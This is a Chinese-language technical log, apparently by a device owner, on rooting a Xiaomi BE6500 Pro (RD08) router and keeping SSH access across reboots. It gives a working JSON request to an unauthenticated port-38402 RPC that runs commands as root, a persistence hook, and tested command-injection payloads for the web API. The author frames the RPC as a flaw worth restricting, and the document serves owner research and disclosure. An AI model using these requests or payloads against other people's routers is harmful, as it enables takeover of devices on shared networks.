# 01 设备与 root 远程登录

> RD08 记录集 · 第 1 部分 · [返回总览](00-速览与附录.md)

<a id="s1"></a>
## 1. 设备与 root / SSH

### 1.1 设备身份与固件

| 项 | 值 |
| --- | --- |
| 型号 / 代号 | 小米 BE6500 Pro / **RD08**；board `qcom,ipq5332-ap-mi01.2` |
| 固件 | 1.1.123，`miwifi_rd08_all_10c3b_1.1.123.bin`（83.6 MB） |
| 启动槽 | `rootfs`（槽 0），`rootfs_1` 为待升级/回滚槽；`flag_boot_rootfs=0`、`flag_boot_success=1` |
| 安全启动 | `/proc/xiaoqiang/secboot_enable` = `1`（启用） |
| 主机名 | `XiaoQiang` |
| 通道 | `xiaoqiang_version.version.CHANNEL` = `release` |
| 内存 | 884,464 kB 总量，约 413,520 kB 可用（`MemAvailable`） |
| 存储 | 根 36 MB 只读；无 USB（`/sys/bus/usb/devices` 为空），不能外挂扩容 |
| 当前运行模式 | `NETMODE='whc_cap'`、`CAP_MODE='router'`（路由模式）；LAN `192.168.31.1/24`，WAN `192.168.2.185/24` |
| 进程数 / uptime | 219 个进程 / 约 2 小时（采集时） |

安全启动的四项核实（A/B）：

| 项 | 证据 | 结论 |
| --- | --- | --- |
| U-Boot 含验签 | 字符串 `miwifi_secboot_images_signature_check`、`signature check image fail!! upgrade abort` | 存在 |
| TZ 提供验签服务 | `/sys/sec_upgrade/miwifi_sec_auth`、`/sys/module/seccrypt` 已加载 | 存在 |
| `secboot_enable` | `cat /proc/xiaoqiang/secboot_enable` → `1` | **启用** |
| 消费方 | `usr/sbin/secboot_upgrade_check.sh:11` 在值为 1 时加载 `/lib/upgrade/secboot_img_check.sh`（`mkxqimage -c` + TZ 验签） | 升级路径会验签 |

**含义**：改包 / 改 rootfs 重刷在签名层被阻断；`sysupgrade`、原厂↔第三方互刷、降级均不可行（B）。

### 1.2 root 入口：miio_mpkg 的 38402 RPC

**结论**：`/usr/sbin/miio_mpkg` 在 `0.0.0.0:38402` 提供**无任何认证**的本地 TCP RPC，命令表里的 `_local.mpm_exec` 会把 `params.cmd` 交给 `popen()` 以 **root** 执行（A）。

静态与运行态双向确认（A/B）：

| 证据 | 内容 |
| --- | --- |
| 二进制 | `/usr/sbin/miio_mpkg`（334,451 B，AArch64 ELF，节区表被裁剪但保留 `.dynsym`） |
| 入口地址 | `main=0x4237cc` → `mainloop_rpc_init=0x4235a4` → `tcp_rpc_agent_init=0x424ad0` |
| 监听参数 | `sin_port=htons(0x9602)=38402`，`sin_addr=htonl(0)=0.0.0.0`；日志串 `tcp rpc server listening on 0.0.0.0:%d` |
| 命令注册 | `mible_rpc_agent_append_cmd`（0x415f50）追加 `_local.module_downgrade`、`_local.mpm_exec` |
| 执行链 | `_local.mpm_exec`（0x42444c）→ `arch_os_read_cmdline_result`（0x422b24）→ `snprintf` + `popen(cmd,"r")` + `fgets`（最多重试 3 次） |
| 启动条件 | `uci -q get miio_ot.ot.bound` = `1`（米家绑定；本机满足，否则 RPC 不启动） |
| 套接字归属 | `/proc/net/tcp` 中 `9602` → inode 19953；`/proc/12594/fd/6 -> socket:[19953]`，`/proc/12594/exe -> /usr/sbin/miio_mpkg` |

请求与响应（实测）：

```json
{"id":766255,"method":"_local.mpm_exec","params":{"cmd":"id"}}
{"id":766255,"result":[{"rc":23,"stdout":"uid=0(root) gid=0(root)\n","stderr":""}]}
```

两个必须知道的协议细节：

- 返回值里的 `rc` **不是退出码**，而是 stdout 的字节数（`id` 为 23，`uname -a` 为 81）。
- 处理函数只 `fgets` **stdout 第一行（≤1023 字节）**，多行输出需自行合并；stderr 单独回传。

**限制面**（A/C）：

| 限制 | 说明 |
| --- | --- |
| 来源不可达 | WAN v4 / v6 均被 `zone_wan_src_REJECT` 拒绝；IoT 网段被 DROP；仅 **LAN 内**可用 |
| 绑定依赖 | 解除米家绑定（`ot.bound≠1`）后 `miio_mpkg` 不启动，RPC 与“重启后开 SSH”手段一并消失 |
| 不能塞包 | 组件升级走 4 级证书链（root CA → mijia open cert → manu cert → firmware sign，校验 OU / serial / model），不能借升级包机制绕过签名（B） |
| 稳定性 | 偶发不回包：服务空闲后的首个连接可能直接关闭/超时，重试通常成功 → 脚本需带重试与超时 |

**这既是本次拿 root 的入口，也是设备本身的一个安全缺陷**：即使不开 SSH，同 LAN 任意主机也能以 root 执行命令（A）。若要收敛，可用防火墙把 38402 限制为仅管理机 IP（属写操作，本轮未做）。

### 1.3 SSH 启用与重启后恢复

#### 1.3.1 为什么绕开系统自带的 dropbear 启动逻辑

`/etc/init.d/dropbear` 有两道闸门（A/B，与 1.1.96 字节完全相同）：

```sh
# 稳定版不能打开ssh服务
flg_ssh=`nvram get ssh_en`
channel=`/sbin/uci get /usr/share/xiaoqiang/xiaoqiang_version.version.CHANNEL`
if [ "$flg_ssh" != "1" -o "$channel" = "release" ]; then
    return 0
fi
```

实测 `ssh_en=0`、`CHANNEL=release`，两个条件都不满足，`S19dropbear` 链接存在但进程不会启动。
只改 `ssh_en` 仍被 `CHANNEL=release` 拦住；而 `CHANNEL` 文件在 squashfs 上不可改，改 `/etc/init.d/dropbear` 又随重启丢失（A）。

**因此选择完全绕开 init 脚本、手动启动 dropbear**：代价是重启后失效，收益是零持久改动。

#### 1.3.2 运行逻辑链

```text
PC ──(SSH 22, 公钥)──> dropbear(手动启动, host key 在 /data/ssh)
                             │
                             └─ root shell

入口（重启后）：
PC ──(TCP 38402, 无认证)──> miio_mpkg ──popen(root)──> sh /data/ssh/enable_ssh.sh
                                                          ├─ tmpfs 覆盖 /root + chmod 755
                                                          ├─ 还原 /root/.ssh/authorized_keys
                                                          └─ 启动 dropbear -p 22 -r /data/ssh/...
```

#### 1.3.3 设备侧恢复脚本 `/data/ssh/enable_ssh.sh`

```sh
#!/bin/sh
grep -qw /root /proc/mounts 2>/dev/null || mount -t tmpfs tmpfs /root
chmod 755 /root
mkdir -p /root/.ssh
cp /data/ssh/authorized_keys /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
killall dropbear 2>/dev/null
sleep 1
/usr/sbin/dropbear -p 22 -r /data/ssh/dropbear_rsa_host_key
echo "ssh ready"
```

源码同步保存在 `scripts/rd08_enable_ssh.sh`。

#### 1.3.4 PC 端一键恢复（走 RPC，不需要先有 SSH）

```powershell
python "c:\Users\Ming\Desktop\BE6500Pro\RD08_root_ssh\scripts\rd08_enable_ssh.py"
```

脚本只调用设备上已持久化的 `/data/ssh/enable_ssh.sh`，不在本地拼长命令；每次请求用随机 `id`，带 3 次重试。

**幂等性实测**（A）：

```text
{"rc":9,"stdout":"ssh ready"}   (第 1 次)
{"rc":9,"stdout":"ssh ready"}   (第 2 次)
netstat: 0.0.0.0:22 LISTEN / :::22 LISTEN
ps: 1 个监听进程 + 1 个会话子进程
```

脚本用 `killall dropbear` 后再启动，重复执行不会产生多个监听实例，可安全重跑。

**运行态核对（第二轮，A）**：`ps` 里只有 **1 个监听进程**，其余是每个 SSH 会话派生的子进程，不是多个独立实例。用
`ssh -o BatchMode=yes -o PubkeyAuthentication=no -o PreferredAuthentications=password root@192.168.31.1`
探测，服务端返回 `Permission denied (publickey,password)` → 运行实例**同时接受公钥与密码**，与 `/etc/config/dropbear` 的 `PasswordAuth/RootPasswordAuth=on` 一致。因此 22 端口的安全性直接取决于 root 密码强度（`$1$` MD5 crypt，算法较旧）。

#### 1.3.5 首次建立时实际执行过的命令（留档）

```sh
# 1. /root 只读 → tmpfs 覆盖（关键）
mount -t tmpfs tmpfs /root
mkdir -p /root/.ssh && chmod 700 /root/.ssh
chmod 755 /root

# 2. 公钥（RSA 3072；本版本不认 ed25519 用户公钥）
base64 -d /tmp/k.b64 > /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys

# 3. host key 放持久分区
mkdir -p /data/ssh
/usr/bin/dropbearkey -t rsa -f /data/ssh/dropbear_rsa_host_key
chmod 600 /data/ssh/dropbear_rsa_host_key

# 4. 启动
killall dropbear
/usr/sbin/dropbear -p 22 -r /data/ssh/dropbear_rsa_host_key

# 5. 固化（把公钥和脚本一起放 /data，供重启后复现）
cp /root/.ssh/authorized_keys /data/ssh/authorized_keys
chmod 600 /data/ssh/authorized_keys
```

验证：

```sh
id; uname -m; cat /proc/xiaoqiang/secboot_enable
# uid=0(root) gid=0(root)
# aarch64
# 1
```

#### 1.3.6 客户端（PC）配置

`C:\Users\Ming\.ssh\config`：

```sshconfig
Host rd08
    HostName 192.168.31.1
    User root
    Port 22
    IdentityFile ~/.ssh/id_rsa_rd08
    UserKnownHostsFile ~/.ssh/known_hosts_rd08
    StrictHostKeyChecking yes
    HostKeyAlgorithms +ssh-rsa
    PubkeyAcceptedAlgorithms +ssh-rsa
```

- 用 PuTTY / Xshell / 手机 SSH 客户端时同理：必须显式允许 `ssh-rsa` 主机密钥算法与 RSA/SHA-1 公钥签名。
- 有效私钥是 `id_rsa_rd08`（无口令，注意保管）；`id_ed25519_rd08` 为本版本无用产物（ed25519 被拒），可删。
- 主机指纹固定保存在 `~/.ssh/known_hosts_rd08`。
- 想更省事可给私钥加口令：`ssh-keygen -p -f id_rsa_rd08`（配合 ssh-agent）。

#### 1.3.7 持久化落点（决定“什么改动会活过重启”）

| 路径 | 类型 | 可写 | 重启 |
| --- | --- | --- | --- |
| `/` | squashfs（`mtdblock30`） | **否（ro）** | 不变 |
| `/root` | 本次手动挂 tmpfs | 是 | **丢失** |
| `/etc`（除下列 bind 外） | ramfs | 是 | **丢失** |
| `/etc/config`、`/etc/crontabs` 等 9 个目录 | `/dev/mapper/sec_cfg` ext4 的 bind | 是 | 保留 |
| `/data`（`ubi24:cfg` ubifs） | 持久 | 是 | 保留 |
| `/data/ssh` | 在 `/data` 之上 | 是 | 保留（存 host key、公钥、脚本、备份） |

> `/etc` 可写但重启即丢；写在 `/etc/config` 的是持久的。这条差异贯穿全文（§3.2、§7.3）。

#### 1.3.8 开机自启（已实施：fw3 include）

**先纠正一个此前的错误结论（A）**：本机 dropbear v2017.75 编译时把公钥路径定死为
`/etc/dropbear/authorized_keys`（二进制字符串可证），**不是** `~/.ssh/authorized_keys`。
`/etc` 是 ramfs，所以重启后公钥消失、SSH 必然拒绝登录。2026-11-14 实机复现并据此修复。

持久化机制借用原厂 fw3 的 include（与社区 `auto_ssh.sh` 同款思路）：

```sh
uci set firewall.ssh_boot=include
uci set firewall.ssh_boot.type='script'
uci set firewall.ssh_boot.path='/data/ssh/ensure_ssh.sh'
uci set firewall.ssh_boot.enabled='1'
uci commit firewall
```

- 配置落在 `/etc/config/firewall`（`sec_cfg` bind），**跨重启、跨 OTA 保留**（`remove.conf` 不含 firewall）。
- fw3 在开机（`S19firewall`）和每次 `fw3 reload` 时执行该脚本，比 cron 早，且属原厂支持机制。
- 脚本 [ensure_ssh.sh](scripts/ensure_ssh.sh) 只做三件事：`/root` 挂 tmpfs、把 `/data/ssh/authorized_keys`
  铺回 `/etc/dropbear/authorized_keys` 与 `/root/.ssh/`、端口不在监听时启动 dropbear。
- 幂等实测（A）：连续执行两次，`rc=0`，dropbear PID 不变，说明健康时不重启进程。
- 重启实测（A）：2026-11-14 07:53:30 重启，07:54:00 fw3 执行 include 并拉起 dropbear
  （`/data/ssh/ensure.log` 记录 `dropbear started (pid 5662)`），全程未用 RPC 恢复，SSH 直接可登。

回滚：

```sh
uci delete firewall.ssh_boot && uci commit firewall
rm -f /data/ssh/ensure_ssh.sh
```

改动前备份：`/data/ssh/backup/firewall.<时间戳>`。本方案**未**改 nvram / bdata / crash 分区，也未降级固件。

### 1.4 刷机回滚（MIWIFIRepairTool 流程）

工具与镜像：

| 路径 | 用途 |
| --- | --- |
| `flashing\MIWIFIRepairTool.x86.exe` + `libcurl.dll`、`ucrtbased.dll`、`vcruntime140.dll`、`vcruntime140d.dll` | 恢复模式刷机工具 |
| `firmware\miwifi_rd08_all_10c3b_1.1.123.bin`（87,706,132 B ≈ 83.6 MB） | 当前设备固件，回滚用 |

步骤：

1. 双击 `flashing\MIWIFIRepairTool.x86.exe`（UAC 允许）。
2. 选「本地上传」→ 浏览选择 `firmware\miwifi_rd08_all_10c3b_1.1.123.bin`。
3. 网卡选接路由器的以太网口，下一步。
4. 路由器断电 → 按住 Reset → 通电 → 指示灯闪烁 → 松开 Reset。
5. 等 TFTP 传输完成（约 83.6 MB）并自动重启（3~5 分钟）。
6. 浏览器打开 `http://192.168.31.1:8080`，重新走设置向导。

注意事项（A/B）：

- 刷机会**恢复出厂**，`/data/ssh`（host key、公钥、恢复脚本、配置备份）一并丢失，刷完需重新执行 §1.3.5。
- 恢复模式**拒绝** 1.0.46 / 1.1.96 / 1.1.87 的降级镜像（格式/几何不匹配），降级路线已放弃。
- 本流程只用于“变砖恢复 / 回到 1.1.123”，不是日常手段；`secboot_enable=1` 下不要尝试第三方镜像。

### 1.5 故障排查记录

本节合并两类历史问题：root/SSH 建立过程中的坑，以及 AP 模式“手机没网”。

#### 1.5.1 五个关键坑（按耗时排序）

| # | 现象 | 真实原因 | 解法 | 等级 |
| --- | --- | --- | --- | --- |
| 1 | 第一条 RPC 成功，后续全部无响应（连 `echo` 都不回） | 守护进程按 `id` 去重，固定 `id:1` 被丢弃 | 每次请求用随机 `id` | A |
| 2 | 长命令（约 >500 字节）静默失败，stderr 也为空 | RPC 的 cmd 缓冲区有限，超长被截断后 shell 语法错误 | 拆成多条短命令；密钥用 base64 分块（每块 180 字符）再 `base64 -d` 合并 | A |
| 3 | 往 `/root/.ssh/authorized_keys` 写文件失败 | `/` 是 squashfs 只读，`/root` 在只读层上（`touch /root/t1` → rc=1） | `mount -t tmpfs tmpfs /root` 覆盖后再写 | A |
| 4 | 公钥已就位、`authorized_keys` 权限 600，仍 `Permission denied`，服务端只有 `Exit before auth ... 0 fails` | 新建 tmpfs 的根目录默认 **1777**（world-writable + sticky），dropbear **静默拒绝**这种家目录下的 `authorized_keys` | `chmod 755 /root` | A |
| 5 | 客户端报 `no mutual signature algorithm` / `Permission denied (publickey)` | 本机 dropbear 是 **v2017.75**：只支持 RSA host key 和 `ssh-rsa`（RSA/SHA-1）签名 | 客户端加 `HostKeyAlgorithms +ssh-rsa`、`PubkeyAcceptedAlgorithms +ssh-rsa`；用户公钥也用 RSA（ed25519 公钥会被忽略） | A |

补充结论：

- `dropbearkey -t ed25519` / `-t ecdsa` 在本版本直接报 `Unknown key type`，不要浪费时间（A）。
- `/usr/bin/dropbearkey` 是指向 `../sbin/dropbear` 的符号链接（多 applet），可正常生成 RSA key（A）。
- 镜像内 `/etc/dropbear/dropbear_rsa_host_key` 是 0 字节占位文件，不要依赖它（B）。
- `netstat` 会把 38402 错标为 `dropbear`（BusyBox netstat 的 PID 归属 bug），真实归属需用 inode 交叉验证（A）。

#### 1.5.2 AP 模式“手机没网”：Wi-Fi 白名单

**根因**：不是 AP 模式本身，而是小米的 Wi-Fi 白名单只允许了一台设备（A）。

现场证据（路由模式下读取）：

```text
/data/etc/config/wifiaccess   →  config global 'cfg'  option enable '1'
/data/etc/config/wifiwlist    →  config core 'maclist'  list mac '70:1A:B8:CB:BB:05'
```

`70:1A:B8:CB:BB:05` 正是 PC 的无线 MAC。由此：

- 白名单开启，且名单里只有 PC；
- AP/中继模式下路由器没有外网，无法通过小米云端把新设备自动加入白名单；
- 手机等其他设备关联时被拒（早期 `wireless.cfg023579.macfilter='allow'` + `maclist='70:1A:B8:CB:BB:05'` 就是这套白名单落到 SSID 上的结果）。

切到路由模式时 `/etc/config/wireless` 被重新生成（变成匿名 `@wifi-iface[0/1]`），SSID 上的 `macfilter` 选项随之消失，手机“又能上网了”——这是配置被重建，不是问题消失。`wifiwlist` 里的 MAC 仍在，模式再切回去并重新下发时手机还会被挡（A/C）。

**已执行的修复（可回滚）**：

```sh
mkdir -p /data/ssh/backup
cp /data/etc/config/wifiaccess /data/ssh/backup/wifiaccess.bak
cp /data/etc/config/wifiwlist  /data/ssh/backup/wifiwlist.bak

uci set wifiaccess.cfg.enable='0'        # 关闭 Wi-Fi 访问控制（白名单）
uci -q delete wifiwlist.maclist.mac      # 清空白名单
uci commit wifiaccess
uci commit wifiwlist
```

结果：`wifiaccess` 中 `enable '0'`，`wifiwlist` 中 `maclist` 为空。启动项 `macfilter`（WAN 侧 `mode='black'` + mesh 列表）**未改动**，它管的是转发层，不是 Wi-Fi 准入（A）。

回滚：

```sh
cp /data/ssh/backup/wifiaccess.bak /etc/config/wifiaccess
cp /data/ssh/backup/wifiwlist.bak  /etc/config/wifiwlist
# 或直接在小米后台重新开启「Wi-Fi 白名单」
```

切回 AP 模式后的验证清单：

1. `uci show wireless` 里 SSID 段**没有** `macfilter` 选项；
2. 手机连 `Zhou` / `Zhou-5G`，看 `iw dev wl0 station dump | grep -c ^Station` 是否增加；
3. 手机拿到的 IP/网关是否来自上游（AP 模式应为 `192.168.2.x` / 网关 `192.168.2.1`）；
4. 若仍无网，再查上游 DHCP 与 DNS（`cat /tmp/dhcp.leases`、`cat /etc/resolv.conf`）。

> 风险提示：小米 App/云可能重新下发「Wi-Fi 白名单」。手机再次被挡时先查 `/etc/config/wifiaccess` 的 `enable`（C）。

#### 1.5.3 已关闭的 Web 注入链（1.1.123 复核）

早期公开的 RD08 root 链依赖 MAC 过滤接口的 `name` 参数命令注入。本轮复核结论：**在 1.1.123 上已失效**（A）。

| 项目 | 1.1.123 实测 |
| --- | --- |
| `xqsystem/set_macfilter_rules`（h2ls 1.1.96 链第一步） | **404**（字符串仍在字节码里，但路由未注册） |
| `xqsystem/set_macfilter_rule` / `get_macfilter_info` / `setMacfilterMode` | 全部 404 |
| 现行接口 | `api/xqnetwork/set_wifi_macfilter`、`wifi_macfilter_info` → 200 |
| `manually_add` name=`zztest` | `{"code":0}`，规则写入（随后删除） |
| `manually_add` name=`x$(sleep 3)y` | 0.42 s 返回 `{"code":0}`，`sleep` 未执行、规则未写入 |
| 其他载荷（反引号、`;`、`|`、`&&`、`&`、换行、`${IFS}`） | 全部静默丢弃，属字符级白名单而非转义 |

相关旁证（B/A）：

| 文件 / 接口 | 结论 |
| --- | --- |
| `usr/sbin/macfilter`、`usr/sbin/sysapi`、`etc/init.d/dropbear` | 与 1.1.96 **字节完全相同** |
| `XQFirewall.lua` | 21,943 B，与 1.1.96 哈希相同，仍含 `/usr/sbin/macfilter` 命令前缀 |
| `XQSecureUtil.lua` | 11,991 → 11,993 B：唯一实质改动是一个过滤常量由 9 字节变 11 字节（其后整体位移） |
| `xqsystem.lua` | 115,844 → 114,877 B，两套 MACFILTER 接口字符串只剩一套 |
| `api/misystem/set_config_iotdev` | `bssid` / `user_id` 含特殊字符返回 500；`ssid=x$(sleep 3)y` 可存但不进 shell |
| xmir-patcher 的 `exploit_3/4/1` | 路由存在、返回正常，diag 未变；`exploit_2`、`connect7 get_icon` 未测 |

**结论**：1.1.123 上不依赖 Web 注入拿 root，实际入口就是 §1.2 的 38402 RPC（A）。

#### 1.5.4 如何关闭 / 彻底还原

```sh
# 关闭本次 SSH（立即生效，重启本来也不会有）
killall dropbear
umount /root            # 还原只读的 /root
```

```sh
# 若想删除所有痕迹（可选）
rm -rf /data/ssh        # 会同时删掉 host key、公钥、恢复脚本、配置备份
```

```powershell
# 客户端侧：删除 C:\Users\Ming\.ssh\config 中的 Host rd08 段
# 以及 C:\Users\Ming\.ssh\id_rsa_rd08*
```

**始终未被改动的项**：`nvram`（含 `ssh_en`、`bootflag` 等）、`/proc/xiaoqiang/secboot_enable`、任何分区表 / U-Boot / 固件文件、`xiaoqiang_version.version.CHANNEL`。

可选的“开机自启”方案（本次**未做**，属持久改动）：在 `/data` 放启动钩子，由 `/etc/crontabs/root` 调用 `enable_ssh.sh`；或改 `/etc/init.d/dropbear` 的闸门（会随固件升级丢失并改动系统文件）。两者都比当前方案侵入，按需再决定。
